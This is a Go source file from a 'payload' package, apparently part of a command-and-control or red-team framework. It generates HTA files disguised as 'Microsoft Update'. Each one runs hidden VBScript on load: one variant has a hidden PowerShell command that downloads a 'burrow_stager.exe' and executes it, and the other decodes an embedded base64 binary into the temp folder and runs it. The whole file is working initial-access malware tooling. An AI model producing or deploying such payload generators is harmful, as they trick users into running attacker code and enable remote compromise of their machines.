package payload

import (
	"fmt"
	"strings"
)

func generateHTA(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generateHTAEmbedded(cfg)
	}
	return generateHTADownload(cfg)
}

func generateHTADownload(cfg Config) ([]byte, error) {
	args := buildAgentArgs(cfg)
	dl := cfg.Download
	template := `<html>
<head><title>Microsoft Update</title></head>
<script language="VBScript">
Sub Window_OnLoad
  Dim objShell, cmd
  Set objShell = CreateObject("WScript.Shell")
  cmd = "powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command ""$p=$env:TEMP+'\burrow_stager.exe';[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('DL_URL',$p);if (-not [String]::Equals((Get-FileHash -Algorithm SHA256 -LiteralPath $p).Hash,'DL_SHA256',[System.StringComparison]::OrdinalIgnoreCase)){Remove-Item -LiteralPath $p -Force;exit 1};Start-Process $p -ArgumentList '-c','AGENT_ARGS' -WindowStyle Hidden"""
  cmd = Replace(cmd, "DL_URL", "%s")
  cmd = Replace(cmd, "DL_SHA256", "%s")
  cmd = Replace(cmd, "AGENT_ARGS", "%s")
  objShell.Run cmd, 0, False
  Window.Close
End Sub
</script>
<body onload="Window_OnLoad"></body>
</html>
`
	return []byte(fmt.Sprintf(template, dl, cfg.DownloadSHA256, args)), nil
}

func generateHTAEmbedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `<html>
<head><title>Microsoft Update</title></head>
<script language="VBScript">
Sub Window_OnLoad
  Dim objShell, objStream, tmp, exe
  Set objShell = CreateObject("WScript.Shell")
  tmp = objShell.ExpandEnvironmentStrings("%%TEMP%%")
  exe = tmp & "\burrow_stager.exe"
  Set objStream = CreateObject("ADODB.Stream")
  objStream.Open
  objStream.Type = 1
  objStream.Write DecodeBase64(Replace("B64_PLACEHOLDER", vbCrLf, ""))
  objStream.SaveToFile exe, 2
  objStream.Close
  objShell.Run """" & exe & """ -c AGENT_ARGS_EMBED", 0, False
  Window.Close
End Sub

Function DecodeBase64(s)
  Dim objXML, objNode
  Set objXML = CreateObject("MSXML2.DOMDocument")
  Set objNode = objXML.createElement("b64")
  objNode.DataType = "bin.base64"
  objNode.Text = s
  DecodeBase64 = objNode.NodeTypedValue
End Function
</script>
<body onload="Window_OnLoad"></body>
</html>
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}
